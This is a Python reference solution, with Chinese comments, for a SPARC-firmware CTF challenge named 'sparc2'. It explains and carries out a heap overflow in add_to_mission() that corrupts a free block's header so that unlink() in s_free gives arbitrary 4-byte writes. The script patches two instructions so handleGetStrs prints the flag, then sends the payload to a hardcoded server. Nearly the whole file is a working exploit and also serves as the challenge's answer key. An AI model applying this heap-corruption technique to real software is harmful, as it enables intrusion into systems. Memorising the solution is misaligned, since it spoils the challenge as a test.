#!/usr/bin/env python3
"""参考解法：Sun? On My Sat? Again? (sparc2)

漏洞在 add_to_mission()：memcpy(mission_buffer + offset*4, payload, len) 不检查
边界，能覆写 mission_buffer 后面那个空闲块的头（prevSize/prev/size 位域）。
随后 s_free() 走 s_malloc 的 unlink()：
    blk->prev->next = blk->next   -> 向 (prev + 12) 写 next
    blk->next->prev = blk->prev   -> 向 (next + 8)  写 prev
即一次 4 字节任意写。当写入值 next 不在 0x40000000~0x7fffffff 时
isValidAddr(next) 为假，第二半 unlink 被跳过，等于“干净”的任意 4 字节写。

本靶场固件（按当前工具链重编）里的两个关键点：
  1) printf() 带 %d/%s 的格式化输出会在固件内异常退出（跑不到正常打印），
     但 puts(str) 正常；
  2) check_mission() 里打印 mission step 的 printf("Step: %d ...") 因此走不通。

所以不去改 check_mission，而是直接改 handleGetStrs()（index<=9 分支）：
  0x4000245c: ld  [%g2 + %g1], %g1   -> sethi %hi(0x40020b00), %o0  (11100082)
  0x40002460: mov %g1, %o0           -> or    %o0, 0x320, %o0      (90122320)
  => puts(0x40020b20) 即 puts(flag)，0x40020b20 是本靶场固件的 flag 字符串地址。

第二个写必须用 offset 偏移量 ii=1（make_write_payload 的第三个参数）：
第一次溢出/释放后堆布局变化，第二个溢出块头相对 mission_buffer 的位置前移了
4 个 word（16 字节），沿用 ii=0 时第二次写不会落到目标块头上。

最后一个 GETSTRS 分片（03 02 00）触发 handleGetStrs -> puts(flag)。

用法：
  HS_HOST=119.45.187.186 HS_PORT=17221 HS_TOKEN=xxx python solve_ref.py
"""
import os
import re
import socket
import struct
import sys
import time

# handleGetStrs() 里两条被替换的指令编码（sparc-gaisler-rtems5-as 验证）
PATCH_1 = (0x4000245C, 0x11100082)  # sethi %hi(0x40020b00), %o0
PATCH_2 = (0x40002460, 0x90122320)  # or    %o0, 0x320, %o0   -> 0x40020b20 (flag)

word_size = 4
buff_len = 32
header_len = 2 * word_size
block_len = (buff_len + header_len + 0x3F) & (~0x3F)


def make_write_payload(addr: int, val: int, ii: int = 0) -> bytes:
    start_pad = b"A" * 8
    inside_pad = b""
    links = struct.pack(">II", addr - 0xC, val)
    fake_size_len = header_len + len(links) + len(inside_pad)
    fake_size_prev_len = buff_len - fake_size_len
    prev_size_f = struct.pack(">I", (0 << 31) | (fake_size_prev_len & 0x7FFFFFF))
    fake_size_f = struct.pack(">I", (1 << 31) | (fake_size_len & 0x7FFFFFF))
    payload = prev_size_f + fake_size_f + links
    payload += fake_size_f
    payload = start_pad + payload
    offset = (4 + block_len - len(payload) - header_len) >> 2
    offset -= 4 * ii
    payload = struct.pack("BB", len(payload), offset) + payload
    return struct.pack("BB", len(payload) + 2, 6) + payload


def preamble(packet_id: int, length: int) -> bytes:
    return struct.pack(">BBIHH", 8, 1, 0xDEADBEEF, packet_id, length + 9)


def build_payload() -> bytes:
    p = make_write_payload(PATCH_1[0], PATCH_1[1], 0)
    p += make_write_payload(PATCH_2[0], PATCH_2[1], 1)
    p += struct.pack(">BBB", 3, 2, 0)  # GETSTRS 分片：触发 puts(flag)
    return preamble(1, len(p)) + p


def solve(host: str, port: int, token: str, elf_path: str | None = None, timeout: float = 25.0) -> str:
    payload = build_payload()
    s = socket.create_connection((host, port), timeout=10)
    s.settimeout(0.5)
    try:
        s.sendall(f"TEAM {token}\n".encode())
        buf = b""
        deadline = time.time() + timeout
        sent = False
        while time.time() < deadline:
            if not sent and b"Mission Server" in buf:
                s.sendall(payload.hex().encode() + b"\n")
                sent = True
            try:
                d = s.recv(4096)
                if not d:
                    break
                buf += d
            except socket.timeout:
                pass
            m = re.search(rb"SATCTF\{[0-9a-fA-F]+\}", buf)
            if m:
                return m.group(0).decode()
        if not sent:  # 没等到 banner 也发一次
            s.sendall(payload.hex().encode() + b"\n")
            end = time.time() + 5
            while time.time() < end:
                try:
                    d = s.recv(4096)
                    if not d:
                        break
                    buf += d
                except socket.timeout:
                    pass
                m = re.search(rb"SATCTF\{[0-9a-fA-F]+\}", buf)
                if m:
                    return m.group(0).decode()
        m = re.search(rb"SATCTF\{[0-9a-fA-F]+\}", buf)
        return m.group(0).decode() if m else ""
    finally:
        s.close()


if __name__ == "__main__":
    host = os.getenv("HS_HOST", "119.45.187.186")
    port = int(os.getenv("HS_PORT", "17221"))
    token = os.getenv("HS_TOKEN", "")
    flag = solve(host, port, token)
    print("FLAG:", flag)
    sys.exit(0 if flag else 1)
